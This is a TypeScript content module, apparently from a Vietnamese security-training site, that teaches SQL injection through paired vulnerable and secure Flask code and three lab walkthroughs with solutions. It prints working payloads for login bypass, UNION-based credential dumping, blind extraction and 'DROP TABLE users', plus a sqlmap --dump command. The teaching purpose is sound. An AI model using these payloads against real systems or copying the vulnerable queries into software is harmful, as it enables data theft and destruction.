import { VulnModule } from "../vulnerabilities";

export const sqli: VulnModule = {
  id: "sqli",
  title: "SQL Injection (SQLi)",
  icon: "Database",
  category: "Injection",
  severity: "Critical",
  owaspRef: "A03:2021 - Injection",
  description:
    "SQL Injection xảy ra khi dữ liệu không đáng tin cậy được gửi đến trình thông dịch SQL như một phần của command hoặc query. Dữ liệu độc hại của attacker có thể lừa trình thông dịch thực thi các lệnh ngoài ý muốn hoặc truy cập dữ liệu trái phép.",
  howItWorks: `Khi ứng dụng web xây dựng SQL query bằng cách nối chuỗi trực tiếp với input từ người dùng, attacker có thể chèn thêm SQL code vào query gốc.

Ví dụ query gốc:
SELECT * FROM users WHERE username = '[USER_INPUT]'

Nếu attacker nhập: ' OR '1'='1
Query trở thành:
SELECT * FROM users WHERE username = '' OR '1'='1'

Điều kiện '1'='1' luôn đúng → trả về TẤT CẢ users.`,
  impact: [
    "Bypass authentication (đăng nhập không cần mật khẩu)",
    "Đọc toàn bộ dữ liệu trong database",
    "Sửa đổi hoặc xóa dữ liệu",
    "Thực thi lệnh hệ thống (trong một số trường hợp)",
    "Chiếm quyền kiểm soát database server",
  ],
  prevention: [
    "Sử dụng Parameterized Queries (Prepared Statements)",
    "Sử dụng ORM (Object-Relational Mapping)",
    "Input validation và sanitization",
    "Principle of Least Privilege cho database accounts",
    "Web Application Firewall (WAF)",
  ],
  examples: [
    {
      title: "Search Form - User Lookup",
      vulnerableCode: `@app.route('/search')
def search():
    username = request.args.get('username', '')
    # ❌ VULNERABLE: String concatenation
    query = f"SELECT * FROM users WHERE username = '{username}'"
    cursor.execute(query)
    results = cursor.fetchall()
    return render_template('results.html', users=results)`,
      secureCode: `@app.route('/search')
def search():
    username = request.args.get('username', '')
    # ✅ SECURE: Parameterized query
    query = "SELECT * FROM users WHERE username = ?"
    cursor.execute(query, (username,))
    results = cursor.fetchall()
    return render_template('results.html', users=results)`,
      explanation:
        "Parameterized query tách biệt SQL code và data. Database engine xử lý parameter như data thuần túy, không phải code SQL.",
      exploitExample: `# Input đơn giản - bypass authentication
' OR '1'='1' --
' OR '1'='1' /*

# UNION-based injection - đọc data từ bảng khác
' UNION SELECT 1,username,password FROM admin_users --

# Error-based injection - trích xuất thông tin
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables)) --

# Time-based blind injection
' OR IF(1=1, SLEEP(5), 0) --

# Stacked queries
'; DROP TABLE users; --`,
    },
    {
      title: "Login Form Authentication Bypass",
      vulnerableCode: `@app.route('/login', methods=['POST'])
def login():
    user = request.form['username']
    pwd = request.form['password']
    # ❌ VULNERABLE
    query = f"SELECT * FROM users WHERE username='{user}' AND password='{pwd}'"
    result = db.execute(query).fetchone()
    if result:
        session['user'] = result['username']
        return redirect('/dashboard')
    return 'Invalid credentials'`,
      secureCode: `@app.route('/login', methods=['POST'])
def login():
    user = request.form['username']
    pwd = request.form['password']
    # ✅ SECURE: Parameterized + hashed password
    query = "SELECT * FROM users WHERE username = ?"
    result = db.execute(query, (user,)).fetchone()
    if result and check_password_hash(result['password'], pwd):
        session['user'] = result['username']
        return redirect('/dashboard')
    return 'Invalid credentials'`,
      explanation:
        "Ngoài parameterized query, passwords cần được hash (bcrypt/argon2) thay vì lưu plaintext.",
      exploitExample: `# Bypass login
Username: admin' --
Password: anything

# Hoặc
Username: ' OR 1=1 --
Password: anything

# Login as specific user
Username: admin'/*
Password: */OR '1'='1`,
    },
  ],
  relatedTools: ["SQLMap", "Burp Suite", "OWASP ZAP", "Havij"],
  labs: [
    {
      id: "sqli-lab-1",
      title: "SQLi Lab 1: Basic SQL Injection",
      difficulty: "Beginner",
      category: "SQL Injection",
      description:
        "Khai thác form tìm kiếm user đơn giản để trích xuất tất cả users từ database.",
      objective:
        "Tìm cách hiển thị tất cả users thay vì chỉ user bạn tìm kiếm.",
      hints: [
        "Thử nhập một dấu nháy đơn (') vào ô tìm kiếm",
        "Quan sát error message - nó tiết lộ SQL query structure",
        "Sử dụng OR với một điều kiện luôn đúng",
      ],
      solution: `Nhập vào search box: ' OR '1'='1

Query trở thành:
SELECT * FROM users WHERE username = '' OR '1'='1'

Kết quả: Tất cả users được hiển thị.`,
      tools: ["Browser", "Burp Suite"],
      steps: [
        "Mở form tìm kiếm user",
        "Thử tìm kiếm bình thường để hiểu flow",
        "Nhập dấu ' để test SQL injection",
        "Phân tích error message",
        "Craft payload: ' OR '1'='1",
        "Quan sát kết quả - tất cả records được trả về",
      ],
    },
    {
      id: "sqli-lab-2",
      title: "SQLi Lab 2: UNION-Based SQLi",
      difficulty: "Intermediate",
      category: "SQL Injection",
      description:
        "Sử dụng UNION SELECT để trích xuất data từ bảng khác trong database.",
      objective: "Tìm table chứa admin credentials và dump password.",
      hints: [
        "Đầu tiên xác định số columns bằng ORDER BY",
        "Sử dụng UNION SELECT NULL,NULL,... để match số columns",
        "Query information_schema.tables để tìm tên bảng",
        "Query information_schema.columns để tìm tên cột",
      ],
      solution: `# Step 1: Tìm số columns
' ORDER BY 1-- (OK)
' ORDER BY 2-- (OK)  
' ORDER BY 3-- (OK)
' ORDER BY 4-- (Error) → 3 columns

# Step 2: Tìm tables
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--

# Step 3: Tìm columns trong admin table
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='admin_users'--

# Step 4: Dump data
' UNION SELECT username,password,NULL FROM admin_users--`,
      tools: ["Browser", "Burp Suite", "SQLMap"],
      steps: [
        "Xác nhận SQL injection tồn tại",
        "Xác định số columns bằng ORDER BY",
        "Sử dụng UNION SELECT để tìm các bảng",
        "Tìm columns trong bảng mục tiêu",
        "Dump credentials",
      ],
    },
    {
      id: "sqli-lab-3",
      title: "SQLi Lab 3: Blind SQL Injection",
      difficulty: "Advanced",
      category: "SQL Injection",
      description:
        "Khai thác Blind SQLi khi ứng dụng không hiển thị kết quả query trực tiếp.",
      objective:
        "Sử dụng boolean-based hoặc time-based technique để trích xuất admin password.",
      hints: [
        "Quan sát sự khác biệt giữa response khi điều kiện TRUE vs FALSE",
        "Sử dụng SUBSTRING() để lấy từng ký tự",
        "Có thể dùng SLEEP() cho time-based blind SQLi",
        "SQLMap với --technique=B hoặc --technique=T rất hiệu quả ở đây",
      ],
      solution: `# Boolean-based: Lấy từng ký tự password
' AND SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='a'--
' AND SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='b'--
...tiếp tục cho đến khi tìm đúng ký tự...

# Time-based:
' AND IF(SUBSTRING((SELECT password FROM admin WHERE id=1),1,1)='a', SLEEP(5), 0)--

# Với SQLMap:
sqlmap -u "http://target/search?q=test" --technique=BT --dump`,
      tools: ["Burp Suite Intruder", "SQLMap", "Custom Python script"],
      steps: [
        "Xác nhận blind SQLi (true/false responses khác nhau)",
        "Xác định database type",
        "Enumerate tables",
        "Extract data character by character",
        "Hoặc sử dụng SQLMap để tự động hóa",
      ],
    },
  ],
  references: [
    {
      title: "OWASP SQL Injection",
      url: "https://owasp.org/www-community/attacks/SQL_Injection",
    },
    {
      title: "PortSwigger SQL Injection",
      url: "https://portswigger.net/web-security/sql-injection",
    },
    { title: "SQLMap Documentation", url: "https://sqlmap.org/" },
  ],
};
